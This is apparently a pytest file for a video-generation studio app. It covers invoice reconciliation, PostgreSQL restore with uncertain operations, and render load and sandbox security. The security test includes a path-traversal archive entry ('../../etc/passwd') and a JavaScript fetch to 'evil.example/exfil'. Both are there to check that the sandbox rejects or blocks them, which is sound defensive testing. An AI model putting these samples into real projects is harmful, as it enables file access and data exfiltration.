"""Phases H, I, J tests: invoice adjustment reconciliation, PG restore with pending ops, load concurrency & security."""

from __future__ import annotations

import hashlib
import io
import json
import os
import shutil
import subprocess
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from uuid import uuid4

import pytest
from cryptography.fernet import Fernet
from fastapi.testclient import TestClient
from sqlalchemy import select
from studio.api import create_app
from studio.artifact_gc import run_artifact_gc
from studio.config import Config
from studio.contracts import canonical
from studio.db import (
    Account,
    Artifact,
    BillableEvent,
    BudgetMovement,
    BudgetReservation,
    Job,
    ProviderOperation,
    Publication,
    Review,
    User,
    Version,
    Workspace,
    bootstrap,
    create_schema,
    db,
)
from studio.finance import classify_financial_precision, record_or_reconcile_billable_event
from studio.manifest import inspect_archive
from studio.media.qa import validate_video
from studio.media.sandbox_runner import dynamic_renderer_status, render_authored_project
from studio.storage import encrypt, file_hash, store_file
from studio.worker import Worker


def _zip_bytes(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for path, content in files.items():
            zf.writestr(path, content)
    return buf.getvalue()


def test_phase_h_delayed_invoice_reconciliation_and_precision(tmp_path):
    assert classify_financial_precision("unavailable", None) == "unknown"
    assert classify_financial_precision(None, 0) == "unknown"
    assert classify_financial_precision("provider_reported", 120000) == "provider_reported"
    assert classify_financial_precision("invoice_reconciled", 150000) == "invoice_reconciled"

    conf = Config(
        database_url=f"sqlite:///{tmp_path / 'phase_h.db'}",
        data_dir=tmp_path,
        permit_http=True,
        encryption_key=Fernet.generate_key().decode(),
        environment_workspace="phase-h",
    )
    create_schema(conf)
    slug = bootstrap(conf, "Phase H", "fin@phaseh.test", "A very secure Phase H password 123")
    with db(conf, write=True) as session:
        ws = session.scalar(select(Workspace).where(Workspace.slug == slug))
        user = session.scalar(select(User).where(User.workspace_id == ws.id))
        job = Job(
            workspace_id=ws.id, user_id=user.id, idempotency_key="h-1", request_hash="a" * 64,
            topic="Invoice Drift", status="generating", reserved=2.0, applied={"render": {"narration": False}},
            spec={}, research={}, brief="", config={"entry_mode": "manual", "generation": {"max_cost": 2.0}},
        )
        session.add(job)
        session.flush()
        res = BudgetReservation(
            workspace_id=ws.id, job_id=job.id, idempotency_key="res-h1",
            reserved_micro_usd=2_000_000, status="active",
        )
        op = ProviderOperation(
            workspace_id=ws.id, job_id=job.id, domain="coding_session", provider_id="openai_agents",
            model_id="gpt-6-sol", operation_type="start_execution", idempotency_key="op-h1",
            attempt_ref="att-h1", state="unknown", dispatch_attempted=True,
        )
        session.add_all([res, op])
        session.flush()
        ev = record_or_reconcile_billable_event(
            session, workspace_id=ws.id, project_id=None, job_id=job.id, operation_id=op.id,
            target_id=None, provider="openai_agents", model="gpt-6-sol", stage="production",
            event_key="coding:op-h1", cost_micro_usd=100_000, cost_basis="estimated", state="completed",
        )
        ws_id, jid, eid, oid = ws.id, job.id, ev.id, op.id

    app = create_app(conf)
    h = {"X-Studio-Request": "1"}
    with TestClient(app) as client:
        assert client.post(
            "/api/v1/auth/login",
            headers=h,
            json={"email": "fin@phaseh.test", "password": "A very secure Phase H password 123", "workspace": slug},
        ).status_code == 200
        # 1. Invoice adjustment reconciles event + reservation + unknown operation without double counting
        adj1 = client.post(
            f"/api/v1/operations/billable-events/{eid}/reconcile",
            headers=h,
            json={"invoice_ref": "inv_2026_12_001", "actual_cost_usd": 0.145, "provider_units": {"input_tokens": 9000}},
        )
        assert adj1.status_code == 200, adj1.text
        d1 = adj1.json()["data"]
        assert d1["cost_basis"] == "invoice_reconciled"
        assert d1["cost_usd"] == pytest.approx(0.145)
        assert d1["reconciliation_version"] == 2

        # 2. Idempotent repeat does NOT double-adjust reservation or bump version
        adj2 = client.post(
            f"/api/v1/operations/billable-events/{eid}/reconcile",
            headers=h,
            json={"invoice_ref": "inv_2026_12_001", "actual_cost_usd": 0.145},
        )
        assert adj2.status_code == 200
        assert adj2.json()["data"]["reconciliation_version"] == 2

    with db(conf) as session:
        res_row = session.scalar(select(BudgetReservation).where(BudgetReservation.job_id == jid))
        assert res_row.settled_micro_usd == 145_000
        movs = list(session.scalars(select(BudgetMovement).where(BudgetMovement.job_id == jid)))
        assert len(movs) == 2
        assert movs[1].movement_type == "adjust" and movs[1].amount_micro_usd == 45_000
        op_row = session.get(ProviderOperation, oid)
        assert op_row.state == "completed" and op_row.cost_basis == "invoice_reconciled"
        events = list(session.scalars(select(BillableEvent).where(BillableEvent.workspace_id == ws_id)))
        assert len(events) == 1


def test_phase_i_restore_with_inflight_and_uncertain_operations_on_postgresql(tmp_path, monkeypatch):
    pg_dsn = os.getenv("STUDIO_TEST_POSTGRES_DSN")
    pg_dump = shutil.which("pg_dump") or r"C:\Program Files\PostgreSQL\18\bin\pg_dump.exe"
    psql = shutil.which("psql") or r"C:\Program Files\PostgreSQL\18\bin\psql.exe"
    if not pg_dsn or not Path(pg_dump).is_file() or not Path(psql).is_file():
        pytest.skip("PostgreSQL 18 + pg_dump + psql required for DB/media restore verification")

    import psycopg
    from sqlalchemy.engine import make_url

    base_url = make_url(pg_dsn)
    src_db = f"avs_src_{uuid4().hex[:8]}"
    dst_db = f"avs_dst_{uuid4().hex[:8]}"
    admin_dsn = base_url.set(database="postgres", drivername="postgresql").render_as_string(hide_password=False)
    src_url = base_url.set(database=src_db).render_as_string(hide_password=False)
    dst_url = base_url.set(database=dst_db).render_as_string(hide_password=False)

    with psycopg.connect(admin_dsn, autocommit=True) as conn:
        conn.execute(f'CREATE DATABASE "{src_db}"')
        conn.execute(f'CREATE DATABASE "{dst_db}"')

    src_dir = tmp_path / "src_data"
    dst_dir = tmp_path / "dst_data"
    key = Fernet.generate_key().decode()
    try:
        conf_src = Config(database_url=src_url, data_dir=src_dir, permit_http=True, encryption_key=key)
        create_schema(conf_src)
        slug = bootstrap(conf_src, "Phase I", "ops@phasei.test", "A very secure Phase I password 123")
        with db(conf_src, write=True) as session:
            ws = session.scalar(select(Workspace).where(Workspace.slug == slug))
            user = session.scalar(select(User).where(User.workspace_id == ws.id))
            media = tmp_path / "source_video.mp4"
            subprocess.run(["ffmpeg", "-nostdin", "-v", "error", "-f", "lavfi", "-i",
                            "testsrc2=size=320x180:rate=24:duration=1", "-f", "lavfi", "-i",
                            "sine=frequency=440:duration=1", "-c:v", "libx264", "-c:a", "aac",
                            "-movflags", "+faststart", str(media)], check=True, timeout=30)
            vkey = f"{ws.id}/{uuid4()}"
            vsha, vsz = store_file(conf_src, vkey, media)

            # In-flight ambiguous coding job + paused/uncertain publication
            j_coding = Job(
                workspace_id=ws.id, user_id=user.id, idempotency_key="rest-c", request_hash="r" * 64,
                topic="Restored Ambiguous Coding", status="generating", reserved=2.0, attempt=1,
                step_attempt=2, attempt_ref="att-rest-c", dispatch_attempted=True, remote_id=None,
                stage2_provider="openai_agents", stage2_connection="environment",
                config={
                    "entry_mode": "manual",
                    "stage1": {"provider": "openai"},
                    "stage2": {"provider": "openai_agents"},
                    "generation": {"max_cost": 2.0, "max_iterations": 2, "preset": "fast"},
                },
                applied={"render": {"width": 720, "height": 1280, "fps": 24, "narration": False}},
                spec={"scenes": []}, research={}, brief="B" * 300,
            )
            session.add(j_coding)
            session.flush()
            ver = Version(
                job_id=j_coding.id, number=1, sha256=vsha, spec={}, research={}, qa={"passed": True},
                metadata_={"title": "T", "caption": "C"}, provenance={},
            )
            session.add(ver)
            session.flush()
            session.add(Artifact(version_id=ver.id, kind="video", storage_key=vkey, sha256=vsha, size=vsz, mime="video/mp4", filename="video.mp4"))
            rev = Review(
                job_id=j_coding.id, version_id=ver.id, workspace_id=ws.id, reviewer_id=user.id, decision="approve",
                asset_hash=vsha, metadata_hash="m" * 64, comments="ok", idempotency_key="rev-r", request_hash="q" * 64,
            )
            acc = Account(
                workspace_id=ws.id, platform="instagram", remote_account_id="ig_rest", name="IG", status="ready",
                encrypted=encrypt(conf_src, {"access_token": "tok", "expires_at": "2099-01-01T00:00:00+00:00"}),
            )
            session.add_all([rev, acc])
            session.flush()
            pub = Publication(
                workspace_id=ws.id, job_id=j_coding.id, version_id=ver.id, review_id=rev.id, account_id=acc.id,
                user_id=user.id, asset_hash=vsha, metadata_hash="m" * 64, idempotency_key="pub-rest", request_hash="p" * 64,
                status="needs_reconciliation", encrypted_upload=encrypt(conf_src, {"container_id": "c_rest", "publish_dispatched_at": "2026-12-14T00:00:00+00:00"}),
            )
            session.add(pub)
            j_coding_id, vkey_saved, vsha_saved = j_coding.id, vkey, vsha

        # Snapshot DB via pg_dump & media objects directory
        dump_sql = tmp_path / "backup.sql"
        pg_env = {**os.environ, "PGPASSWORD": base_url.password or ""}
        cli_url = base_url._replace(password=None)
        pg_src_conn = cli_url.set(database=src_db, drivername="postgresql").render_as_string(hide_password=False)
        pg_dst_conn = cli_url.set(database=dst_db, drivername="postgresql").render_as_string(hide_password=False)
        subprocess.run([pg_dump, "--no-owner", "--no-privileges", "-f", str(dump_sql), pg_src_conn], env=pg_env, check=True, timeout=60)
        shutil.copytree(src_dir / "objects", dst_dir / "objects")
        subprocess.run([psql, "-v", "ON_ERROR_STOP=1", "-f", str(dump_sql), pg_dst_conn], env=pg_env, check=True, stdout=subprocess.DEVNULL, timeout=60)

        # Verify restored state preserves artifact hashes, protects GC, and refuses blind duplicate coding/publishing
        conf_dst = Config(database_url=dst_url, data_dir=dst_dir, permit_http=True, encryption_key=key)
        restored_file = dst_dir / "objects" / vkey_saved
        assert restored_file.is_file() and file_hash(restored_file) == vsha_saved
        subprocess.run(["ffmpeg", "-nostdin", "-v", "error", "-xerror", "-i", str(restored_file),
                        "-map", "0:v:0", "-map", "0:a:0", "-f", "null", "-"], check=True, timeout=30)
        gc_report = run_artifact_gc(conf_dst, dry_run=True, grace_seconds=0, quarantine_seconds=0)
        assert gc_report["referenced_count"] == 1 and gc_report["orphan_candidates"] == []

        submit_calls = []
        monkeypatch.setattr("studio.providers.coding_driver.ManagedCodingDriver.recover_submission", lambda self, creds, ref: None)
        monkeypatch.setattr("studio.providers.coding_driver.ManagedCodingDriver.start_execution", lambda self, *a, **kw: submit_calls.append(a))
        monkeypatch.setattr("studio.worker.resolve", lambda *a, **kw: ("openai_agents", "env", {"api_key": "k"}))
        Worker(conf_dst).process_one()
        assert submit_calls == []
        with db(conf_dst) as s:
            j_rest = s.get(Job, j_coding_id)
            assert j_rest.status == "blocked_external" and j_rest.error["code"] == "REMOTE_SUBMISSION_UNKNOWN"
    finally:
        with psycopg.connect(admin_dsn, autocommit=True) as conn:
            for name in (src_db, dst_db):
                conn.execute("SELECT pg_terminate_backend(pid) FROM pg_stat_activity WHERE datname = %s AND pid <> pg_backend_pid()", (name,))
                conn.execute(f'DROP DATABASE IF EXISTS "{name}"')


def test_phase_j_concurrent_render_load_and_security_isolation(tmp_path):
    # 1. Host security & seccomp / archive / Dockerfile checks
    seccomp = json.loads(Path("infra/render-seccomp.json").read_text("utf-8"))
    assert len(seccomp.get("syscalls", [])) >= 1
    assert "USER 10001" in Path("infra/render.Dockerfile").read_text("utf-8") or "10001" in Path("infra/render.Dockerfile").read_text("utf-8")
    with pytest.raises(Exception):
        inspect_archive(_zip_bytes({"../../etc/passwd": b"bad"}))

    if not dynamic_renderer_status()["web_canvas_ready"]:
        pytest.skip("Node + Playwright + FFmpeg required for concurrent render load test")

    # 2. Representative concurrent render qualification (2 then 4 concurrent renders)
    spec = {
        "schema_version": "1.0.0",
        "job_id": str(uuid4()),
        "topic": "Load Test",
        "title": "Load Test",
        "genre": "educational",
        "style_id": "motion_graphics",
        "language": "en",
        "duration_target_seconds": 3,
        "format": {"width": 720, "height": 1280, "fps": 24},
        "hook": "Load",
        "story_beats": ["Beat 1"],
        "scenes": [{"id": "s1", "start_seconds": 0, "end_seconds": 3, "purpose": "P", "visual_direction": "V", "narration": "", "caption_text": "Load", "source_claim_ids": ["c1"]}],
        "source_claims": [{"id": "c1", "claim": "Load claim", "source_urls": ["https://example.test"], "confidence": 0.9}],
        "audio_plan": {"voice_id": "system", "music_rights_profile": "original"},
        "publishing": {"requires_human_approval": True, "suggested_title": "T", "suggested_caption": "C"},
    }
    html = b"<!doctype html><html><body><canvas id='c' width='720' height='1280'></canvas><script type='module' src='./src/main.js'></script></body></html>"
    # Verify outbound fetch attempt does not crash or leak because Playwright aborts egress
    js = b"try { fetch('https://evil.example/exfil'); } catch (e) {} const c=document.getElementById('c').getContext('2d'); window.__AVS_RENDER_FRAME__=(f,t,d,w,h)=>{c.fillStyle='#1e293b';c.fillRect(0,0,w,h);c.fillStyle='#f8fafc';c.fillRect(40+f*4,100,120,120);}; window.__AVS_READY__=true;"
    files = {"index.html": html, "src/main.js": js}
    zbytes = _zip_bytes(files)
    manifest = {
        "schema_version": "2.0.0", "job_id": spec["job_id"], "attempt_id": str(uuid4()),
        "video_spec_sha256": hashlib.sha256(canonical(spec)).hexdigest(),
        "director_brief_sha256": "b" * 64,
        "provider_id": "openai_agents", "provider_model_id": "gpt-6-sol", "remote_session_id": "sess_load",
        "runtime": {"engine": "web_canvas", "version": "1.0.0", "render_command": "avs-web-render --entry index.html", "working_directory": ".", "output": "video.mp4"},
        "generated_source_files": [{"path": k, "sha256": hashlib.sha256(v).hexdigest(), "purpose": "scene"} for k, v in files.items()],
        "assets": [], "requested_settings": {"width": 720, "height": 1280, "fps": 24}, "applied_settings": {"width": 720, "height": 1280, "fps": 24},
        "render_mode": "hybrid", "status": "project_ready", "rendered_mp4_sha256": None,
        "source_artifact_sha256": hashlib.sha256(zbytes).hexdigest(),
    }
    mbytes = json.dumps(manifest).encode("utf-8")

    def run_one(idx: int) -> float:
        t0 = time.monotonic()
        res = render_authored_project(
            spec, mbytes, zbytes, tmp_path / f"load_{idx}",
            options={"width": 720, "height": 1280, "fps": 24, "crf": 25, "preset": "fast", "concurrency": 2, "narration": False, "caption": False, "music": "off"},
        )
        qa = validate_video(res["files"]["video"], {"width": 720, "height": 1280, "fps": 24, "codec": "h264", "narration": False, "music": "off"}, 3)
        assert qa["passed"] is True, qa["errors"]
        return round(time.monotonic() - t0, 3)

    t_start = time.monotonic()
    with ThreadPoolExecutor(max_workers=2) as pool:
        durations_2 = list(pool.map(run_one, range(2)))
    wall_2 = round(time.monotonic() - t_start, 3)

    t4_start = time.monotonic()
    with ThreadPoolExecutor(max_workers=4) as pool:
        durations_4 = list(pool.map(lambda i: run_one(10 + i), range(4)))
    wall_4 = round(time.monotonic() - t4_start, 3)

    print(f"PHASE_J_LOAD: 2c wall={wall_2}s ({durations_2}); 4c wall={wall_4}s ({durations_4})")
    assert len(durations_2) == 2 and len(durations_4) == 4
